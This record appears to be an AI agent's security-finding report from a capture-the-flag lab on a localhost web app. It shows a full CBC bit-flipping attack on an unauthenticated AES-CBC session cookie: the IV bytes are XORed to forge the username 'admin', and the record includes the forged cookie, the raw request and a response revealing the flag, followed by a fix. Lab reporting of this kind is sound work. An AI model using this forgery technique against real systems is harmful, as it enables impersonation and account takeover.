# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"同一 cookie 明文块中仅用户名可预测；基线 \"Welcome, test1!\" 与伪造后 \"Welcome, Welcome admin!\" 形成单变量对照，排除其他因素；flag 随响应正文返回。","parameter":"Cookie: session","payload":"iv[i] ^= 'test1'[i] ^ 'admin'[i] → session=309716795fd2ea5db1fb12fbb1fb05de10a32058702128a919ac988c3f5674f8","reproduction":"1) POST /login username=test1\u0026password=test1，302 响应 Set-Cookie: session=2596086400d2ea5db1fb12fbb1fb05de10a32058702128a919ac988c3f5674f8。2) 以该 cookie GET /welcome 得到 \"Welcome, test1!\" 基线。3) 将 cookie 前 16 字节（IV）按 iv[i]=iv[i]^plain[i]^desired[i] 翻转前 5 字节，得到 session=309716795fd2ea5db1fb12fbb1fb05de10a32058702128a919ac988c3f5674f8。4) 再次 GET /welcome，服务端返回 \"Welcome, Welcome admin! Here is your flag: flag{60afd62a-6165-42f9-9b06-e45c453d2902}!\"，证明用户名字段被成功篡改为 admin。","request":"GET /welcome HTTP/1.1\r\nHost: 127.0.0.1:33008\r\nCookie: session=309716795fd2ea5db1fb12fbb1fb05de10a32058702128a919ac988c3f5674f8\r\n\r\n","response":"HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 213\r\n\r\n\u003c!DOCTYPE html\u003e\r\n\u003chtml\u003e\r\n\u003chead\u003e\r\n    \u003clink rel=\"stylesheet\" href=\"/static/style.css\"\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n    \u003ch1\u003eWelcome, Welcome admin! Here is your flag: flag{60afd62a-6165-42f9-9b06-e45c453d2902}!\u003c/h1\u003e\r\n\u003c/body\u003e\r\n\u003c/html\u003e","severity":"high","solution":"改用带完整性校验的方案：AEAD（AES-GCM/ChaCha20-Poly1305）或 Encrypt-then-MAC（HMAC-SHA256）；服务端校验 MAC 失败即拒绝；同时服务端不得仅凭 cookie 中的用户名判定权限，应以服务端会话存储为准。","summary":"会话 cookie session 为 Base64/Hex 编码的 IV(16 字节)||AES-CBC 密文(16 字节)，明文仅含用户名（\"test1\"+PKCS#7 填充），未附带任何 MAC/签名校验。攻击者无需密钥，仅对密文前一块（此处为前置 IV）做位翻转即可在已知明文位置篡改用户名为 admin，服务端解密后直接信任用户名，导致任意用户身份伪造并读取 admin 专属 flag。","target":"http://127.0.0.1:33008/","title":"AES-CBC 会话 Cookie 无 MAC 导致身份伪造（越权获取 admin 与 flag） / AES-CBC session cookie without MAC allows identity forgery","type":"auth-bypass"},"identifier":"report_cbc_forgery"}
```

